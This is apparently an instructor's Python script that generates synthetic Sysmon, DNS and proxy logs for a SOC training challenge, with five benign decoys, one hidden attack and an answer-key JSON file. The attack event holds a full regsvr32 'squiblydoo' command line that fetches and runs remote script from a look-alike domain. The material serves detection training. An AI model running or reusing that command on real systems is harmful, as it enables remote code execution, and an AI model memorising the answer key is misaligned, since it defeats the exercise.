#!/usr/bin/env python3
"""
mkiocs.py - Module 8 / Challenge 4 "10C_M4Z3" artefact generator.

INSTRUCTOR / BUILD TOOL. Generates a Sysmon + DNS + proxy set in which exactly
ONE of several "suspicious-looking" activities is genuinely malicious. The rest
are documented, benign, and would be false positives in a real SOC.

THE TRAP: every decoy is chosen to match a *pattern* that a keyword- or
heuristic-driven rule would fire on:

  D1  Invoke-WebRequest to a rare IP       -> legitimate Windows Update helper
  D2  rundll32.exe executing a DLL         -> legitimate printer driver UI
  D3  schtasks.exe creating a task         -> legitimate Google Update task
  D4  A process writing to AppData\\Roaming -> legitimate Slack updater
  D5  A domain with a random-looking label -> legitimate CDN (avast/akamai)

  M   The ACTUAL malicious chain, which uses *none* of the loud techniques:
      regsvr32 /s /u /i:http://... scrobj.dll   (squiblydoo) - LOLBin, no
      file dropped to disk, no obvious random domain, parent is explorer.exe

Students who grep for "powershell" or "AppData" find decoys. The malicious chain
is visible only from the process ancestry plus the absence of a file write.

Run: python3 mkiocs.py --outdir ../../../../samples/Module8/C4_IOC_Maze/artefacts
"""
import argparse
import json
import os
from datetime import datetime, timedelta, timezone

BASE = datetime(2026, 3, 21, 14, 2, 11, tzinfo=timezone.utc)
HOST = "10.10.10.4"


def t(sec):
    return (BASE + timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def events():
    ev = []

    def add(eid, sec, **kw):
        ev.append((eid, t(sec), kw))

    # ---------------- DECOYS -------------------------------------------
    # D1: powershell + Invoke-WebRequest to a bare IP (benign update helper)
    add(1, 3, Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ProcessId=7100,
        CommandLine="powershell -NoProfile -Command \"Invoke-WebRequest -Uri http://20.70.254.11/wu.cab -OutFile $env:TEMP\\wu.cab\"",
        User="WVVM\\SYSTEM", ParentImage="C:\\Windows\\System32\\svchost.exe",
        ParentProcessId=1012)
    add(11, 5, Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        TargetFilename="C:\\Windows\\Temp\\wu.cab", ProcessId=7100)

    # D2: rundll32 loading a DLL from Program Files (printer UI)
    add(1, 17, Image="C:\\Windows\\System32\\rundll32.exe", ProcessId=7432,
        CommandLine="rundll32.exe C:\\Windows\\System32\\printui.dll,PrintUIEntry /il",
        User="WVVM\\LocalAdmin", ParentImage="C:\\Windows\\explorer.exe",
        ParentProcessId=3900)

    # D3: schtasks creating an auto-update task (Google)
    add(1, 26, Image="C:\\Windows\\System32\\schtasks.exe", ProcessId=7604,
        CommandLine="schtasks.exe /Create /TN GoogleUpdateTaskMachineUA /TR C:\\Program Files\\Google\\Update\\GoogleUpdate.exe /sc minute /mo 60",
        User="WVVM\\SYSTEM", ParentImage="C:\\Program Files\\Google\\Update\\GoogleUpdate.exe",
        ParentProcessId=6980)

    # D4: Slack updater writing into AppData\Roaming
    add(1, 34, Image="C:\\Users\\LocalAdmin\\AppData\\Roaming\\Slack\\slack.exe",
        ProcessId=7712, CommandLine='"slack.exe" --update',
        User="WVVM\\LocalAdmin", ParentImage="C:\\Program Files\\Slack\\slack.exe",
        ParentProcessId=4410)
    add(11, 36, Image="C:\\Users\\LocalAdmin\\AppData\\Roaming\\Slack\\slack.exe",
        TargetFilename="C:\\Users\\LocalAdmin\\AppData\\Roaming\\Slack\\logs\\update.log",
        ProcessId=7712)

    # ---------------- THE ACTUAL ATTACK ---------------------------------
    # M1: explorer spawns regsvr32 with /i:http (squiblydoo) - NO file write
    add(1, 61, Image="C:\\Windows\\System32\\regsvr32.exe", ProcessId=8220,
        CommandLine='regsvr32.exe /s /n /u /i:http://update.microsoft-sync.net/v2/pl.txt scrobj.dll',
        User="WVVM\\LocalAdmin", ParentImage="C:\\Windows\\explorer.exe",
        ParentProcessId=3900)
    # M2: regsvr32 makes the outbound connection; DNS resolution for the domain
    add(22, 62, Image="C:\\Windows\\System32\\regsvr32.exe", ProcessId=8220,
        QueryName="update.microsoft-sync.net", QueryStatus="0", QueryResults="45.142.212.61;")
    # M3: regsvr32 spawns nothing and writes nothing - that IS the tell.
    # Its payload runs in-process, so the only artefact is the network event.
    add(3, 62, Image="C:\\Windows\\System32\\regsvr32.exe", ProcessId=8220,
        DestinationIp="45.142.212.61", DestinationPort=80,
        Protocol="tcp", Initiated="true")

    return ev


def xml(ev):
    out = ["<Events>"]
    for eid, ts, kw in ev:
        out.append("<Event><EventData>")
        out.append(f'<Data Name="UtcTime">{ts}</Data>')
        out.append(f'<Data Name="EventID">{eid}</Data>')
        for k, v in kw.items():
            out.append(f'<Data Name="{k}">{v}</Data>')
        out.append("</EventData></Event>")
    out.append("</Events>")
    return "\n".join(out)


def dns_log():
    rows = [
        ("0", t(1), "settings-win.data.microsoft.com", "20.70.254.11"),
        ("0", t(4), "wu.example-windows.net", "20.70.254.11"),
        ("0", t(16), "ctldl.windowsupdate.com", "13.107.4.50"),
        ("0", t(25), "www.google.com", "142.250.200.4"),
        ("0", t(33), "files.slack.com", "34.120.54.15"),
        ("0", t(60), "update.microsoft-sync.net", "45.142.212.61"),
        # a benign CDN with a random label - the D5 decoy
        ("0", t(70), "a1847.g.akamai.net", "23.62.99.70"),
    ]
    hdr = f"{'#':>2} {'timestamp':<26} {'rcode':>5} {'query':<42} {'answer'}"
    out = ["# Windows DNS Client operational log (filtered)", "# host: wvvm (10.10.10.4)",
           hdr, "-" * len(hdr)]
    for i, r in enumerate(rows, 1):
        out.append(f"{i:>2} {r[1]:<26} {r[0]:>5} {r[2]:<42} {r[3]}")
    return "\n".join(out)


def proxy_log():
    rows = [
        (t(3), "GET", "http://20.70.254.11/wu.cab", 0, 200),
        (t(62), "GET", "http://update.microsoft-sync.net/v2/pl.txt", 0, 200),
        (t(70), "GET", "http://a1847.g.akamai.net/f/1847/swf/1.swf", 0, 200),
    ]
    hdr = f"{'timestamp':<26} {'method':<6} {'url':<54} {'bytes_out':>9} {'status'}"
    out = ["# HTTP proxy excerpt - client 10.10.10.4 (wvvm)", hdr, "-" * len(hdr)]
    for ts, m, u, b, s in rows:
        out.append(f"{ts:<26} {m:<6} {u:<54} {b:>9} {s}")
    return "\n".join(out)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--outdir", required=True)
    a = ap.parse_args()
    os.makedirs(a.outdir, exist_ok=True)
    ev = events()
    open(os.path.join(a.outdir, "sysmon_events.xml"), "w").write(xml(ev) + "\n")
    open(os.path.join(a.outdir, "dns_client.log"), "w").write(dns_log() + "\n")
    open(os.path.join(a.outdir, "http_proxy.log"), "w").write(proxy_log() + "\n")

    facts = {
        "malicious_pid": 8220,
        "malicious_lolbin": "regsvr32.exe",
        "malicious_domain": "update.microsoft-sync.net",
        "malicious_ip": "45.142.212.61",
        "decoy_count": 5,
        "decoy_ips": ["20.70.254.11", "142.250.200.4", "34.120.54.15", "23.62.99.70"],
        "technique": "squiblydoo (T1218.010)",
        "files_written_by_attack": 0,
    }
    open(os.path.join(a.outdir, "..", "_facts.json"), "w").write(json.dumps(facts, indent=2))
    print(json.dumps(facts, indent=2))


if __name__ == "__main__":
    main()
